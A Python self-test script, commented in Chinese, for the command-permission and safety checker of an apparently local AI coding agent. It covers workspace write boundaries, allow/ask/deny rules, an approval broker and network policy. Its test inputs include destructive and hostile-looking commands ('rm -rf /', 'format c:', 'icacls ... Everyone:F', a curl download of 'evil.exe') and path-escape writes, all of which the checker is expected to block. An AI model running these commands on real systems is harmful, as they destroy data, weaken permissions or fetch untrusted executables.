"""
Claude Code 风格文件权限自测（纯本地，不连模型、不启服务）。

    D:/soft/miniconda/envs/myenv/python.exe scripts/test_permissions.py

覆盖：
  · 路径归一化（~ / $HOME / MSYS 盘符 / Windows 盘符 / .. 相对路径 / cd 基准）
  · 工作空间根及子树自动可写、额外目录覆盖子目录、嵌套根去重
  · 只校验写目标：只读引用（JDK / Maven / cp 源）不再连坐
  · 越界、deny > ask > allow 规则、四种 defaultMode、denyWrite/denyRead/allowRead
  · 旧 tools.bash.allowed_roots 兼容
  · check_command_safety 集成（黑名单仍在 / 审批回调 / 无回调按拒绝）
  · ApprovalBroker 一次性放行与拒绝
  · 前后端 / 服务端 / 文档接线点静态断言
"""
from __future__ import annotations
from server_sources import server_code, server_ast, tools_code, docs_code  # noqa: E402

import os
import sys
import tempfile
import threading
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from app import permissions as P  # noqa: E402
from app.tools import check_command_safety  # noqa: E402
# --- app.js split helper: concatenate all split files for string-presence checks ---
_APP_JS_SPLIT_FILES = ['app-core.js', 'app-mcp.js', 'app-chat.js', 'app-tools.js', 'app-workspace.js', 'app-tasks.js', 'app-voice.js']
def _read_app_js():
    """Read all app-*.js split files and return concatenated content."""
    parts = []
    for _f in _APP_JS_SPLIT_FILES:
        _p = ROOT / "static" / _f
        if _p.exists():
            parts.append(_p.read_text(encoding="utf-8"))
    return "\n".join(parts)

PASS = 0
FAIL = 0


def check(name, cond, extra=""):
    global PASS, FAIL
    if cond:
        PASS += 1
    else:
        FAIL += 1
        print(f"FAIL  {name}  {extra}")


TMP = tempfile.gettempdir().replace("\\", "/")
# 全部用正斜杠拼接：shlex(posix=True) 会把反斜杠当转义符吃掉，
# 混合分隔符会让 Windows 上的路径断言出现假阴性（历史踩坑）。
WS = TMP + "/dsone_perm_ws"                        # 工作空间根
CWD = WS + "/.dsone/sessions/s1"                    # 会话目录（真实 cwd）
EXTRA = TMP + "/dsone_perm_extra"                   # 额外授权目录
HOME = os.path.expanduser("~")


def nc(p: str) -> str:
    return os.path.normcase(os.path.realpath(os.path.normpath(p.replace("\\", "/"))))


def ev(cmd, perm=None, ws=WS, cwd=CWD, bash_cfg=None):
    return P.evaluate(cmd, cwd=cwd, workspace_root=ws,
                      permissions=perm or {}, bash_cfg=bash_cfg)


# ---------------------------------------------------------------- 路径归一化
check("normalize ~ 展开", P.normalize_path("~/Desktop/x.txt", CWD) == nc(HOME + "/Desktop/x.txt"))
check("normalize $HOME 展开", P.normalize_path("$HOME/a.txt", CWD) == nc(HOME + "/a.txt"))
check("normalize ${HOME} 展开", P.normalize_path("${HOME}/a.txt", CWD) == nc(HOME + "/a.txt"))
check("normalize 相对 .. 解析",
      P.normalize_path("../../../../out.txt", CWD) == nc(os.path.join(TMP, "out.txt")),
      str(P.normalize_path("../../../../out.txt", CWD)))
check("normalize /dev/null 视为伪路径", P.normalize_path("/dev/null", CWD) is None)
if os.name == "nt":
    check("normalize MSYS /c/... 转盘符",
          P.normalize_path("/c/Users/a.txt", CWD) == nc("C:/Users/a.txt"))
    check("normalize Windows 盘符",
          P.normalize_path("D:/work/sub/a.txt", CWD) == nc("D:/work/sub/a.txt"))
check("commonpath 不做字符串前缀误判",
      not P.is_within(nc("D:/workspace2/a.txt"), nc("D:/workspace")))
check("dedupe_roots 去嵌套根",
      len(P.dedupe_roots(["D:/work", "D:/work/maven/sub", "D:/other"])) == 2)

# ---------------------------------------------------------------- 命令解析
w, r = P.extract_command_paths("echo hi > out.txt", CWD)
check("重定向右侧是写目标", any(x.endswith("out.txt") for x in w))
w, r = P.extract_command_paths("cp C:/Windows/hosts F:/dst/a.txt", CWD)
check("cp 最后一个操作数是写目标", len(w) == 1 and "dst" in w[0], str(w))
check("cp 的源只算读路径", any("hosts" in x for x in r) and not any("hosts" in x for x in w))
w, r = P.extract_command_paths("ls C:/Program Files/Git/bin", CWD)
check("纯只读命令没有写目标", w == [], str(w))
w, r = P.extract_command_paths("cd /d/work && echo hi > sub/a.txt", CWD) if os.name == "nt" else (None, None)
if os.name == "nt":
    check("cd 更新后续相对路径基准", any("d:\\work\\sub" in x for x in w), str(w))
w, r = P.extract_command_paths("mkdir -p sub/deep && touch sub/deep/a.txt", CWD)
check("写类命令操作数被识别", len(w) >= 2, str(w))

# ---------------------------------------------------------------- 工作空间边界
perm = {"defaultMode": "acceptEdits", "additionalDirectories": [EXTRA]}
check("工作空间根直属文件可写", ev("echo hi > " + WS + "/README.md", perm).action == "allow")
check("工作空间子文件夹可写（原缺陷）",
      ev("echo hi > " + WS + "/src/deep/a.txt", perm).action == "allow")
check("会话目录可写", ev("echo hi > note.txt", perm).action == "allow")
check("额外目录的子文件夹可写",
      ev("echo hi > " + EXTRA + "/maven/apache-maven-3.9.8/bin/mvn", perm).action == "allow")
check("只读引用不连坐",
      ev("ls C:/Program Files/Git/bin", perm).action == "allow")
check("cp 只读源不连坐",
      ev("cp C:/Windows/System32/hosts " + WS + "/a.txt", perm).action == "allow")
check(".. 逃逸被识别为越界",
      ev("echo hi > ../../../../README.md", perm).action == "ask")
check("~ 写桌面被识别为越界",
      ev("echo hi > ~/Desktop/x.txt", perm).action == "ask")
d = ev("echo hi > ~/Desktop/x.txt", perm)
# Windows 上 normcase 会把路径小写化、并统一成反斜杠，断言按归一化后比较。
check("越界给出完整路径而非 basename", "desktop" in d.reason.lower() and d.violations)
check("越界文案列出可写根",
      WS.replace("\\", "/").lower() in d.reason.replace("\\", "/").lower())

# ---------------------------------------------------------------- 模式 / 规则
check("dontAsk 越界直接拒绝",
      ev("echo hi > ~/Desktop/x.txt", {"defaultMode": "dontAsk"}).action == "deny")
check("bypassPermissions 越界放行",
      ev("echo hi > ~/Desktop/x.txt", {"defaultMode": "bypassPermissions"}).action == "allow")
check("manual 下工作空间内写也要确认",
      ev("echo hi > " + WS + "/a.txt", {"defaultMode": "manual"}).action == "ask")
check("manual 下只读命令直接放行",
      ev("ls C:/Windows", {"defaultMode": "manual"}).action == "allow")
check("acceptEdits 工作空间内写自动放行",
      ev("echo hi > " + WS + "/a.txt", {"defaultMode": "acceptEdits"}).action == "allow")

deny_perm = {"defaultMode": "bypassPermissions",
             "deny": ["Bash(rm -rf:*)"], "allow": ["Bash(rm -rf:*)"]}
check("deny 优先于 allow", ev("rm -rf " + WS + "/tmp", deny_perm).action == "deny")
check("deny 规则也压过 bypassPermissions",
      ev("rm -rf " + WS + "/tmp", deny_perm).rule == "Bash(rm -rf:*)")
ask_perm = {"defaultMode": "acceptEdits", "ask": ["Bash(git push:*)"],
            "allow": ["Bash(git:*)"]}
check("ask 优先于 allow", ev("git push origin main", ask_perm).action == "ask")
allow_perm = {"defaultMode": "manual", "allow": ["Bash(git status:*)"]}
check("allow 规则可免去 manual 询问", ev("git status", allow_perm).action == "allow")

fs_perm = {"defaultMode": "bypassPermissions",
           "filesystem": {"denyWrite": ["**/*.env"]}}
check("denyWrite 命中即拒绝", ev("echo x > " + WS + "/.env", fs_perm).action == "deny")
fs_perm2 = {"defaultMode": "acceptEdits",
            "filesystem": {"denyRead": ["**/secret.txt"], "allowRead": []}}
check("denyRead 拦截只读引用",
      ev("cat " + WS + "/secret.txt", fs_perm2).action == "deny")
fs_perm3 = {"defaultMode": "acceptEdits",
            "filesystem": {"denyRead": ["**/secret.txt"],
                           "allowRead": [WS + "/secret.txt"]}}
check("allowRead 重新放开 denyRead 区域",
      ev("cat " + WS + "/secret.txt", fs_perm3).action == "allow")

# ---------------------------------------------------------------- 旧配置兼容
legacy = {"_nothing": 1}
d = ev("echo hi > " + EXTRA + "/a.txt",
       {"defaultMode": "acceptEdits"},
       bash_cfg={"allowed_roots": [EXTRA]})
check("旧 allowed_roots 仍作为额外目录生效", d.action == "allow")
check("normalize_permissions 合并旧白名单",
      EXTRA in P.normalize_permissions({}, {"allowed_roots": [EXTRA]})["additionalDirectories"])

# ---------------------------------------------------------------- 工具入口集成
cfg = {"_workspace_root": WS, "_permissions": {"defaultMode": "acceptEdits"}}
ok, why = check_command_safety("echo hi > " + WS + "/sub/a.txt", cfg, CWD)
check("check_command_safety 放行工作空间子目录", ok, why)
ok, why = check_command_safety("ls C:/Program Files/Git/bin", cfg, CWD)
check("check_command_safety 放行只读引用", ok, why)
ok, why = check_command_safety("rm -rf /", cfg, CWD)
check("check_command_safety 仍拦黑名单", not ok and "黑名单" in why, why)
ok, why = check_command_safety("echo hi > ~/Desktop/x.txt", cfg, CWD)
check("无审批回调时按拒绝处理", not ok and "未启用授权通道" in why, why)
cfg2 = dict(cfg)
cfg2["_approval_cb"] = lambda p: {"action": "allow", "reason": "用户已授权"}
ok, why = check_command_safety("echo hi > ~/Desktop/x.txt", cfg2, CWD)
check("审批回调放行后命令通过", ok, why)
cfg3 = dict(cfg)
cfg3["_approval_cb"] = lambda p: {"action": "deny", "reason": "用户拒绝了本次执行"}
ok, why = check_command_safety("echo hi > ~/Desktop/x.txt", cfg3, CWD)
check("审批回调拒绝时保留原因", not ok and "用户拒绝" in why, why)

# ---------------------------------------------------------------- 审批通道
events: list[dict] = []
sse = events.append
b = P.ApprovalBroker()
results: list[dict] = []


def _wait_request(action):
    t = threading.Thread(target=lambda: results.append(
        b.request({"call_id": "c1", "command": "echo hi > ~/x.txt", "violations": []},
                  sse=sse, timeout=5)))
    t.start()
    for _ in range(200):
        if events:
            break
        time.sleep(0.01)
    token = events[-1]["token"]
    ok2, msg = b.resolve(token, action)
    t.join(2)
    return ok2, msg


ok2, _ = _wait_request("allow_once")
check("broker 推 approval_required 事件",
      any(e.get("type") == "approval_required" for e in events))
check("broker allow_once 放行", ok2 and results[-1]["action"] == "allow")
ok3, _ = _wait_request("deny")
check("broker deny 拒绝", ok3 and results[-1]["action"] == "deny")
check("broker 推 approval_resolved 事件",
      any(e.get("type") == "approval_resolved" for e in events))
check("broker 拒绝未知 token", b.resolve("not-exist", "allow_once")[0] is False)
check("broker 拒绝非法 action", b.resolve("not-exist", "maybe")[0] is False)

# ---------------------------------------------------------------- 接线点静态断言
tools_py = tools_code()
config_py = (ROOT / "app" / "config.py").read_text(encoding="utf-8")
server_py = server_code()
app_js = _read_app_js()
styles = (ROOT / "static" / "styles.css").read_text(encoding="utf-8")
readme = docs_code()
check("tools.py 已接入权限判定", "perms.evaluate" in tools_py)
check("config.py 暴露 permissions", "get_permissions_config" in config_py
      and "save_permissions_config" in config_py)
check("server.py 注入工作空间根", "_workspace_root" in server_py)
check("server.py 用独立 diff_roots 装配扫描根",
      'bash_cfg["_diff_extra_roots"]' in server_py and '"diff_roots"' in server_py)
check("server.py 不再覆写 allowed_roots 兼作 diff 根",
      'bash_cfg["allowed_roots"] =' not in server_py)
check("file_diff 优先读 _diff_extra_roots",
      '"_diff_extra_roots"' in (ROOT / "app" / "file_diff.py").read_text(encoding="utf-8"))
check("config.json 含新增安全段",
      all(k in (ROOT / "config.json").read_text(encoding="utf-8")
          for k in ("opaqueCommands", "readMode", "diff_roots", "network_policy", "env_mode")))
check("server.py 提供审批 API", "/api/approval" in server_py and "/api/permissions" in server_py)
check("server.py 提供审批回调", "_approval_cb" in server_py)
check("前端登记审批 SSE 类型", "approval_required" in app_js
      and "approval_resolved" in app_js)
check("前端两入口都处理审批", app_js.count("showApprovalIn(") >= 3)
check("前端目录权限卡片", "目录权限（工作空间边界）" in app_js)
check("审批卡片样式存在", ".approval-box" in styles)
check("README 记录文件权限模型", "### 文件权限（对齐 Claude Code）" in readme)
check("config.json 含 permissions 段",
      '"permissions"' in (ROOT / "config.json").read_text(encoding="utf-8"))

# ---------------------------------------------------------------- 边界加固（2026-11-15）
opq_ask = {"defaultMode": "acceptEdits", "opaqueCommands": {"mode": "ask"}}
opq_deny = {"defaultMode": "acceptEdits", "opaqueCommands": {"mode": "deny"}}
opq_log = {"defaultMode": "acceptEdits", "opaqueCommands": {"mode": "log"}}
opq_off = {"defaultMode": "acceptEdits", "opaqueCommands": {"mode": "off"}}
bypass_cases = [
    "python -c \"open('F:/outside/secret.txt','w').write('x')\"",
    "pip install requests", "npm install foo", "curl -o C:/evil.exe http://x/y",
    "bash -c 'echo hi'", "nohup python -c 'print(1)' &",
]
for cmd in bypass_cases:
    check("不透明命令识别：" + cmd[:20], bool(P.find_opaque_commands(cmd)))
    check("ask 模式拦住不透明命令：" + cmd[:20], ev(cmd, opq_ask).action == "ask")
    check("deny 模式拒绝不透明命令：" + cmd[:20], ev(cmd, opq_deny).action == "deny")
    check("log 模式只记录不改行为：" + cmd[:20], ev(cmd, opq_log).action == "allow")
check("off 模式不产生命中", ev(bypass_cases[0], opq_off).opaque_hits == [])
check("只读子命令白名单：git status", P.find_opaque_commands("git status") == [])
check("只读子命令白名单：python --version", P.find_opaque_commands("python --version") == [])
check("只读子命令白名单：pip list", P.find_opaque_commands("pip list") == [])
check("git push 仍不透明", P.find_opaque_commands("git push origin main") == ["git"])
check("extra 可扩展不透明命令", P.find_opaque_commands("mytool run", extra=["mytool"]) == ["mytool"])
check("exempt 可豁免", P.find_opaque_commands("python -c 'x'", exempt=["python"]) == [])
check("Decision 带 opaque_hits / out_of_scope_reads",
      "opaque_hits" in ev(bypass_cases[0], opq_log).as_dict()
      and "out_of_scope_reads" in ev("cat C:/Windows/hosts", opq_log).as_dict())

# ---- here-doc 正文是数据、不是命令（2026-11-27 编排写 report.md 实测）----
# 旧实现把整段正文喂给 shlex + 管道切分：Markdown 表格的 `|` 变管道符，
# 单元格里的 pip / gradle 变命令首词，写一份普通报告也弹授权，worker 卡
# 到 300 秒超时自动拒绝，整个编排 8 分钟收不了尾。
REPORT_CMD = ("cat > report.md << 'EOF'\n"
              "# Python / Java / Go 简版对比报告\n"
              "| 维度 | Python | Java | Go |\n"
              "| 生态 | pip + PyPI | Maven/Gradle | go build |\n"
              "EOF\n"
              "echo ---written--- && cat report.md")
check("heredoc 正文的表格竖线不再切出伪命令",
      P.find_opaque_commands(REPORT_CMD) == [],
      P.find_opaque_commands(REPORT_CMD))
check("heredoc 引入行（含写目标重定向）保留",
      "> report.md" in P.strip_quoted_heredoc_bodies(REPORT_CMD))
check("heredoc 正文的 pip / gradle 不进入扫描文本",
      "pip" not in P.strip_quoted_heredoc_bodies(REPORT_CMD))
check("ask 模式下写 Markdown 报告不再弹授权",
      ev(REPORT_CMD, opq_ask).action == "allow",
      ev(REPORT_CMD, opq_ask).as_dict())
check("heredoc 正文不再产生假的越界读路径",
      ev(REPORT_CMD, opq_ask).out_of_scope_reads == [],
      ev(REPORT_CMD, opq_ask).out_of_scope_reads)
check("写目标仍被正确解析",
      any(p.endswith("report.md") for p in ev(REPORT_CMD, opq_ask).write_targets),
      ev(REPORT_CMD, opq_ask).write_targets)
check("heredoc 之后的真实命令仍被扫描",
      P.find_opaque_commands("cat > a.md << 'EOF'\n| pip |\nEOF\npip install foo")
      == ["pip"])
check("裸 <<EOF 正文保守保留（shell 会展开，不能削弱检测）",
      "pip install foo" in P.strip_quoted_heredoc_bodies(
          "cat > a.md << EOF\n$(pip install foo)\nEOF"))
check("未闭合的 heredoc 返回原文",
      P.strip_quoted_heredoc_bodies("cat > a.md << 'EOF'\n| pip |")
      == "cat > a.md << 'EOF'\n| pip |")
check("<<- 带引号定界符同样剥离",
      "pip" not in P.strip_quoted_heredoc_bodies(
          "cat > a.md <<- 'EOF'\n\t| pip |\n\tEOF\n"))

read_deny = {"defaultMode": "acceptEdits", "filesystem": {"readMode": "deny"}}
read_ask = {"defaultMode": "acceptEdits", "filesystem": {"readMode": "ask"}}
read_log = {"defaultMode": "acceptEdits", "filesystem": {"readMode": "log"}}
read_roots = {"defaultMode": "acceptEdits",
              "filesystem": {"readMode": "deny", "readRoots": ["C:/Windows"]}}
check("readMode=deny 拦工作空间外读", ev("cat C:/Windows/hosts", read_deny).action == "deny")
check("readMode=ask 询问工作空间外读", ev("cat C:/Windows/hosts", read_ask).action == "ask")
check("readMode=log 放行只读引用", ev("cat C:/Windows/hosts", read_log).action == "allow")
check("readMode=log 仍记录越界读", bool(ev("cat C:/Windows/hosts", read_log).out_of_scope_reads))
check("readRoots 放行系统目录", ev("cat C:/Windows/hosts", read_roots).action == "allow")
check("readMode=off 不记录",
      ev("cat C:/Windows/hosts",
         {"defaultMode": "acceptEdits", "filesystem": {"readMode": "off"}}
         ).out_of_scope_reads == [])
check("deny 模式压过 bypassPermissions",
      ev("python -c 'x'", {"defaultMode": "bypassPermissions",
                           "opaqueCommands": {"mode": "deny"}}).action == "deny")

# 硬拒绝 / 网络出口 / run_code 内部豁免
for cmd in ["format c:", "diskpart", "del /s C:/Windows/temp",
            "rm -rf ~", "icacls C:/x /grant Everyone:F"]:
    ok, why = check_command_safety(cmd, {"_workspace_root": WS,
                                          "_permissions": {"defaultMode": "bypassPermissions"}}, CWD)
    check("动词级硬拒绝：" + cmd[:16], not ok and "危险动词" in why, why)
ok, why = check_command_safety("curl http://192.168.2.39:6767/x",
                               {"_workspace_root": WS,
                                "_permissions": {"defaultMode": "bypassPermissions"},
                                "network_policy": "deny_private"}, CWD)
check("bash 网络策略拒绝内网", not ok and "网络策略" in why, why)
ok, why = check_command_safety("curl http://192.168.2.39:6767/x",
                               {"_workspace_root": WS,
                                "_permissions": {"defaultMode": "bypassPermissions"},
                                "network_policy": "deny_private",
                                "network_allow_hosts": ["192.168.2.39"]}, CWD)
check("网络白名单放行", ok, why)
ok, why = check_command_safety("curl http://127.0.0.1:5757/v1/models",
                               {"_workspace_root": WS,
                                "_permissions": {"defaultMode": "bypassPermissions"},
                                "network_policy": "deny_private"}, CWD)
check("严格网络策略仍放行本机", ok, why)
check("run_code 内部豁免不透明审批",
      ev("python /tmp/x.py", opq_ask, bash_cfg={"_skip_opaque": True}).action == "allow")

# ---- P3：绕过回归（变量 / MSYS / ~ / junction / 同前缀目录） ----
check("变量展开的动态写目标被标为不透明",
      "dynamic_path" in P.find_opaque_commands("echo x > $OUT/a.txt"))
check("命令替换的动态写目标被标为不透明",
      "dynamic_path" in P.find_opaque_commands("touch $(date +%s).log"))
check("纯读变量不误报动态写目标",
      "dynamic_path" not in P.find_opaque_commands("echo $HOME"))
d = ev("echo x > $OUT/a.txt", opq_ask)
check("动态写目标在 ask 模式下要确认", d.action == "ask")
if os.name == "nt":
    check("MSYS /c/ 路径写越界被识别",
          ev("echo hi > /c/Windows/x.txt", opq_off).action == "ask")
check("cp 目标 ~ 越界被识别", ev("cp a ~/x.txt", opq_off).action == "ask")
check("同前缀目录不放行（F:/project-evil）",
      not P.is_within(os.path.normcase(os.path.realpath("F:/project-evil/a.txt")),
                      P.normalize_root("F:/project")))
# junction / 符号链接：realpath 必须穿透到真实目标，不能只看链接所在目录。
link_root = tempfile.mkdtemp(prefix="dsone-link-outside-")
link = WS + "/link_out"
created_link = False
try:
    if os.path.lexists(link):
        os.remove(link)
    os.symlink(link_root, link, target_is_directory=True)
    created_link = True
except (OSError, NotImplementedError, AttributeError):
    pass
if created_link:
    check("junction/符号链接穿透后判定越界",
          not P.is_within(P.normalize_path(link + "/x.txt", CWD) or "",
                          P.normalize_root(WS) or "")
          and ev("echo hi > " + link + "/x.txt", opq_off).action == "ask")
    os.remove(link)
else:
    check("当前系统不支持建符号链接，跳过 junction 用例", True)

print(f"\n权限模型自测：PASS {PASS} / FAIL {FAIL}")
sys.exit(1 if FAIL else 0)
